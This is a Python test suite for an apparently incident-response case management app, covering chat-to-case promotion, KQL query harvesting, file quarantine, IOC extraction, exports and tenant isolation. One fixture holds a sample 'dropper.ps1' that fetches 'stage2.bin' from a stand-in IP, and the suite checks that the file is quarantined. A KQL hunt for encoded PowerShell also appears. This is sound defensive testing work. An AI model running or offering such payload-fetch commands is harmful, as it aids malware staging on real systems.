"""End-to-end tests for the Unified Incident Workspace Hub (`M1`–`M4`).

Covers:
  1. Promoting an ad-hoc Hunt Chat to an Incident Workspace (`POST /api/cases/from-chat/{id}`)
     with automatic KQL query harvesting, outcome classification, and IOC extraction.
  2. Multi-analyst Hunt Chat linking, shared teammate transcript viewing, and AI context briefing.
  3. Multi-language Query Playbook CRUD + Cross-Incident Global SOC Query Vault search + `.kql`/`.md`/`.json` packs.
  4. Bounded disk-backed Forensic File & Screenshot uploads, SHA-256 verification, executable quarantine,
     CSV IOC extraction into `Case.iocs_json`, and strict cross-tenant isolation.
  5. Upgraded HTML/DOCX/PDF appendices (including embedded screenshot figures) and full cryptographic
     verification of `SHA256SUMS.txt` inside `GET /api/cases/{id}/export-bundle`.
"""
from __future__ import annotations

import hashlib
import io
import zipfile
from pathlib import Path

import httpx
import pytest
from httpx import ASGITransport
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine

from app.auth.permissions import ALL_PERMISSIONS
from app.cases.hub import build_incident_chat_briefing
from app.core.db import Base, get_db
from app.core.security import Principal, get_principal
from app.evidence import registry as ev_reg
from app.main import app
from app.models import Chat, Message


# Tiny valid 1x1 PNG
_TINY_PNG = (
    b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01"
    b"\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\nIDATx\x9cc\x00\x01"
    b"\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00\x00\x00IEND\xaeB`\x82"
)


@pytest.fixture
async def hub_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("SAW_INCIDENT_FILES_DIR", str(tmp_path / "incident_files"))
    monkeypatch.setattr(ev_reg, "_INDEX", tmp_path / "evidence_locker.json")
    monkeypatch.setattr(ev_reg, "_BLOB_DIR", tmp_path / "evidence_blobs")

    engine = create_async_engine(f"sqlite+aiosqlite:///{(tmp_path / 'hub.db').as_posix()}")
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
    Session = async_sessionmaker(engine, expire_on_commit=False, class_=AsyncSession)

    state = {
        "principal": Principal(
            subject="analyst-1",
            email="alice@soc.example.com",
            tenant_id="tenant-alpha",
            role="admin",
            permissions=ALL_PERMISSIONS,
            display_name="Alice SOC",
        )
    }

    async def _override_db():
        async with Session() as s:
            yield s

    async def _override_principal() -> Principal:
        return state["principal"]

    app.dependency_overrides[get_db] = _override_db
    app.dependency_overrides[get_principal] = _override_principal
    try:
        async with httpx.AsyncClient(
            transport=ASGITransport(app=app),
            base_url="http://testserver",
        ) as client:
            yield client, Session, state
    finally:
        app.dependency_overrides.pop(get_db, None)
        app.dependency_overrides.pop(get_principal, None)
        await engine.dispose()


@pytest.mark.asyncio
async def test_create_case_from_chat_and_auto_harvest_kql(hub_env):
    client, Session, _ = hub_env

    async with Session() as db:
        chat = Chat(
            tenant_id="tenant-alpha",
            user_id="analyst-1",
            title="AWS VPC Exfil & IAM Investigation",
            workspace_id="ws-prod",
        )
        db.add(chat)
        await db.flush()
        db.add(
            Message(
                chat_id=chat.id,
                role="user",
                content="Check outbound flows to 198.51.100.77 and role arn:aws:iam::123456789012:role/ProdApiRole",
            )
        )
        db.add(
            Message(
                chat_id=chat.id,
                role="assistant",
                content="Confirmed 148 MB outbound transfer to 198.51.100.77 from compromised account victim@contoso.com.",
                activity_json=[
                    {
                        "kind": "tool",
                        "name": "sentinel_query_kql",
                        "args": {
                            "workspace_id": "ws-prod",
                            "kql": 'AWSVPCFlow | where DstIpAddr == "198.51.100.77" | summarize Bytes=sum(Bytes)',
                        },
                        "duration": 0.42,
                        "kql_stats": {"row_count": 14, "bytes_scanned": 5242880},
                    },
                    {
                        "kind": "tool",
                        "name": "sentinel_query_kql",
                        "args": {
                            "workspace_id": "ws-prod",
                            "kql": 'SigninLogs | where IPAddress == "198.51.100.77" | take 10',
                        },
                        "duration": 0.18,
                        "kql_stats": {"row_count": 0, "bytes_scanned": 1048576},
                    },
                ],
            )
        )
        await db.commit()
        chat_id = chat.id

    res = await client.post(f"/api/cases/from-chat/{chat_id}", json={"severity": "critical"})
    assert res.status_code == 200, res.text
    body = res.json()
    assert body["harvested_queries"] == 2
    case_id = body["case"]["id"]
    assert body["case"]["chat_count"] == 1
    assert body["case"]["query_count"] == 2

    ioc_values = {i["value"] for i in body["case"]["iocs_json"]}
    assert "198.51.100.77" in ioc_values
    assert "victim@contoso.com" in ioc_values

    hub_res = await client.get(f"/api/cases/{case_id}/hub")
    assert hub_res.status_code == 200
    hub_data = hub_res.json()
    outcomes_by_table = {
        q["tables_touched"][0]: (q["outcome"], q["pinned"], q["last_row_count"])
        for q in hub_data["queries"]
    }
    assert outcomes_by_table["AWSVPCFlow"] == ("hit", True, 14)
    assert outcomes_by_table["SigninLogs"] == ("negative_proof", False, 0)


@pytest.mark.asyncio
async def test_multi_analyst_chats_shared_transcript_and_ai_briefing(hub_env):
    client, Session, state = hub_env

    c_res = await client.post(
        "/api/cases",
        json={
            "title": "Incident #9012 — Multi-Analyst Hunt",
            "severity": "critical",
            "workspace_id": "ws-prod",
            "sentinel_incident_number": 9012,
            "iocs_json": [{"value": "203.0.113.44", "type": "ipv4"}],
        },
    )
    assert c_res.status_code == 200
    case_id = c_res.json()["id"]

    # Analyst 1 creates a linked chat via POST /api/chats
    ch1 = await client.post(
        "/api/chats",
        json={"title": "Alice Network Sweep", "case_id": case_id},
    )
    assert ch1.status_code == 200
    assert ch1.json()["case_id"] == case_id
    assert ch1.json()["workspace_id"] == "ws-prod"
    assert ch1.json()["incident_ref"] == "INC-9012"

    # Analyst 2 (Bob) in the same tenant creates an ad-hoc chat with a message and attaches it
    state["principal"] = Principal(
        subject="analyst-2",
        email="bob@soc.example.com",
        tenant_id="tenant-alpha",
        role="admin",
        permissions=ALL_PERMISSIONS,
        display_name="Bob SOC",
    )
    async with Session() as db:
        bob_chat = Chat(tenant_id="tenant-alpha", user_id="analyst-2", title="Bob CloudTrail Pivot")
        db.add(bob_chat)
        await db.flush()
        db.add(Message(chat_id=bob_chat.id, role="user", content="Did 203.0.113.44 call AssumeRole?"))
        db.add(Message(chat_id=bob_chat.id, role="assistant", content="Yes — 9 AssumeRole calls detected."))
        await db.commit()
        bob_chat_id = bob_chat.id

    link_res = await client.post(f"/api/cases/{case_id}/chats", json={"chat_id": bob_chat_id})
    assert link_res.status_code == 200

    # Save a manual query as Bob
    q_res = await client.post(
        f"/api/cases/{case_id}/queries",
        json={
            "title": "CloudTrail AssumeRole from 203.0.113.44",
            "language": "kql",
            "query_text": 'AWSCloudTrail | where SourceIpAddress == "203.0.113.44" and EventName == "AssumeRole"',
            "outcome": "hit",
            "pinned": True,
            "last_row_count": 9,
        },
    )
    assert q_res.status_code == 200

    # Switch back to Alice: Alice can view Bob's linked chat transcript via the Incident Workspace!
    state["principal"] = Principal(
        subject="analyst-1",
        email="alice@soc.example.com",
        tenant_id="tenant-alpha",
        role="admin",
        permissions=ALL_PERMISSIONS,
        display_name="Alice SOC",
    )
    chats_res = await client.get(f"/api/cases/{case_id}/chats")
    assert chats_res.status_code == 200
    assert chats_res.json()["count"] == 2

    tr_res = await client.get(f"/api/cases/{case_id}/chats/{bob_chat_id}/messages")
    assert tr_res.status_code == 200
    assert len(tr_res.json()["messages"]) == 2
    assert "9 AssumeRole calls" in tr_res.json()["messages"][1]["content"]

    async with Session() as db:
        briefing = await build_incident_chat_briefing(db, "tenant-alpha", case_id)
    assert "203.0.113.44" in briefing
    assert "CloudTrail AssumeRole from 203.0.113.44" in briefing
    assert "9 rows" in briefing


@pytest.mark.asyncio
async def test_global_query_vault_and_query_pack_exports(hub_env):
    client, _, _ = hub_env

    c1 = (await client.post("/api/cases", json={"title": "Case One — AWS", "severity": "high"})).json()["id"]
    c2 = (await client.post("/api/cases", json={"title": "Case Two — Endpoint", "severity": "warning"})).json()["id"]

    await client.post(
        f"/api/cases/{c1}/queries",
        json={
            "title": "S3 GetObject Burst",
            "language": "cloudwatch",
            "query_text": "fields @timestamp, eventName | filter eventName = 'GetObject' | stats count() by sourceIPAddress",
            "outcome": "hit",
            "tags": ["exfil", "s3"],
        },
    )
    q2 = (
        await client.post(
            f"/api/cases/{c2}/queries",
            json={
                "title": "Encoded PowerShell Execution",
                "language": "kql",
                "query_text": 'DeviceProcessEvents | where ProcessCommandLine has "-enc" | take 50',
                "outcome": "hit",
                "tags": ["powershell"],
            },
        )
    ).json()

    # Cross-incident search
    v_all = await client.get("/api/cases/queries")
    assert v_all.status_code == 200
    assert v_all.json()["count"] == 2

    v_cw = await client.get("/api/cases/queries?language=cloudwatch&q=GetObject")
    assert v_cw.json()["count"] == 1
    assert v_cw.json()["queries"][0]["case_title"] == "Case One — AWS"

    v_tbl = await client.get("/api/cases/queries?table=DeviceProcessEvents")
    assert v_tbl.json()["count"] == 1
    assert v_tbl.json()["queries"][0]["id"] == q2["id"]

    # Update query outcome & export packs
    patch_res = await client.patch(
        f"/api/cases/{c2}/queries/{q2['id']}",
        json={"outcome": "negative_proof", "pinned": True},
    )
    assert patch_res.status_code == 200
    assert patch_res.json()["outcome"] == "negative_proof"
    assert patch_res.json()["pinned"] is True

    kql_pack = await client.get(f"/api/cases/{c2}/export-queries?format=kql")
    assert kql_pack.status_code == 200
    assert "DeviceProcessEvents" in kql_pack.text

    md_pack = await client.get(f"/api/cases/{c2}/export-queries?format=md")
    assert md_pack.status_code == 200
    assert "```kql" in md_pack.text


@pytest.mark.asyncio
async def test_files_upload_quarantine_ioc_extract_exports_and_tenant_isolation(hub_env):
    client, _, state = hub_env

    c_res = await client.post(
        "/api/cases",
        json={
            "title": "Incident #4401 — Phishing & Token Replay",
            "summary": "Confirmed session token replay and malicious drop.",
            "severity": "critical",
            "sentinel_incident_number": 4401,
        },
    )
    case_id = c_res.json()["id"]

    # 1. Upload PNG screenshot -> safe inline preview allowed
    up_png = await client.post(
        f"/api/cases/{case_id}/files",
        files={"file": ("portal_alert.png", _TINY_PNG, "image/png")},
        data={"description": "Sentinel alert screenshot"},
    )
    assert up_png.status_code == 200, up_png.text
    png_meta = up_png.json()["file"]
    assert png_meta["category"] == "screenshot"
    assert png_meta["is_quarantined"] is False
    assert png_meta["can_inline_image"] is True
    assert png_meta["sha256"] == hashlib.sha256(_TINY_PNG).hexdigest()

    dl_inline = await client.get(f"/api/cases/{case_id}/files/{png_meta['id']}/download?inline=true")
    assert dl_inline.status_code == 200
    assert dl_inline.headers["content-disposition"].startswith("inline;")
    assert dl_inline.headers["x-content-type-options"] == "nosniff"
    assert dl_inline.content == _TINY_PNG

    # 2. Upload CSV IOC list with auto_extract_iocs=true
    csv_bytes = b"indicator,notes\n198.51.100.99,C2 server\ncompromised.user@contoso.com,Phished user\n"
    up_csv = await client.post(
        f"/api/cases/{case_id}/files",
        files={"file": ("iocs.csv", csv_bytes, "text/csv")},
        data={"auto_extract_iocs": "true"},
    )
    assert up_csv.status_code == 200
    assert up_csv.json()["extracted_iocs_count"] == 2
    csv_id = up_csv.json()["file"]["id"]

    prev_res = await client.get(f"/api/cases/{case_id}/files/{csv_id}/preview-text")
    assert prev_res.status_code == 200
    assert "198.51.100.99" in prev_res.json()["text"]

    # 3. Upload PowerShell script -> automatically quarantined, never served inline
    ps1_bytes = b"Invoke-WebRequest http://198.51.100.99/stage2.bin"
    up_ps1 = await client.post(
        f"/api/cases/{case_id}/files",
        files={"file": ("dropper.ps1", ps1_bytes, "text/plain")},
    )
    assert up_ps1.status_code == 200
    ps1_meta = up_ps1.json()["file"]
    assert ps1_meta["is_quarantined"] is True
    dl_ps1 = await client.get(f"/api/cases/{case_id}/files/{ps1_meta['id']}/download?inline=true")
    assert dl_ps1.headers["content-disposition"].startswith("attachment;")

    # 4. Save a KQL query so all hub sections populate in HTML/DOCX/PDF/ZIP exports
    await client.post(
        f"/api/cases/{case_id}/queries",
        json={
            "title": "Token Replay SigninLogs Proof",
            "language": "kql",
            "query_text": 'SigninLogs | where IPAddress == "198.51.100.99"',
            "outcome": "hit",
            "last_row_count": 6,
        },
    )

    # 5. Verify HTML export embeds screenshot & saved query playbook
    html_res = await client.post(f"/api/cases/{case_id}/export-html", json={"theme": "dark"})
    assert html_res.status_code == 200
    assert "Token Replay SigninLogs Proof" in html_res.text
    assert "portal_alert.png" in html_res.text
    assert "data:image/png;base64," in html_res.text

    # 6. Verify Portable ZIP Bundle + cryptographic SHA256SUMS.txt
    zip_res = await client.get(f"/api/cases/{case_id}/export-bundle")
    assert zip_res.status_code == 200
    with zipfile.ZipFile(io.BytesIO(zip_res.content), "r") as zf:
        names = set(zf.namelist())
        assert {
            "case.json",
            "stix-bundle.json",
            "report.pdf",
            "briefing.html",
            "briefing.docx",
            "queries/playbook.kql",
            "queries/playbook.md",
            "queries/queries.json",
            "files/portal_alert.png",
            "files/iocs.csv",
            "SHA256SUMS.txt",
        }.issubset(names)
        # Quarantined file omitted by default unless include_quarantined=true
        assert not any("dropper.ps1" in n for n in names)

        sums_txt = zf.read("SHA256SUMS.txt").decode("utf-8").strip().splitlines()
        assert len(sums_txt) >= 10
        for line in sums_txt:
            expected_sha, arc_path = line.split("  ", 1)
            actual_sha = hashlib.sha256(zf.read(arc_path)).hexdigest()
            assert actual_sha == expected_sha, f"SHA-256 mismatch for {arc_path}"

    # 7. Cross-tenant isolation: tenant-beta must receive 404 on every hub endpoint
    state["principal"] = Principal(
        subject="outsider",
        email="eve@other.example.com",
        tenant_id="tenant-beta",
        role="admin",
        permissions=ALL_PERMISSIONS,
        display_name="Eve",
    )
    assert (await client.get(f"/api/cases/{case_id}/hub")).status_code == 404
    assert (await client.get(f"/api/cases/{case_id}/files/{png_meta['id']}/download")).status_code == 404
    assert (await client.get("/api/cases/queries")).json()["count"] == 0
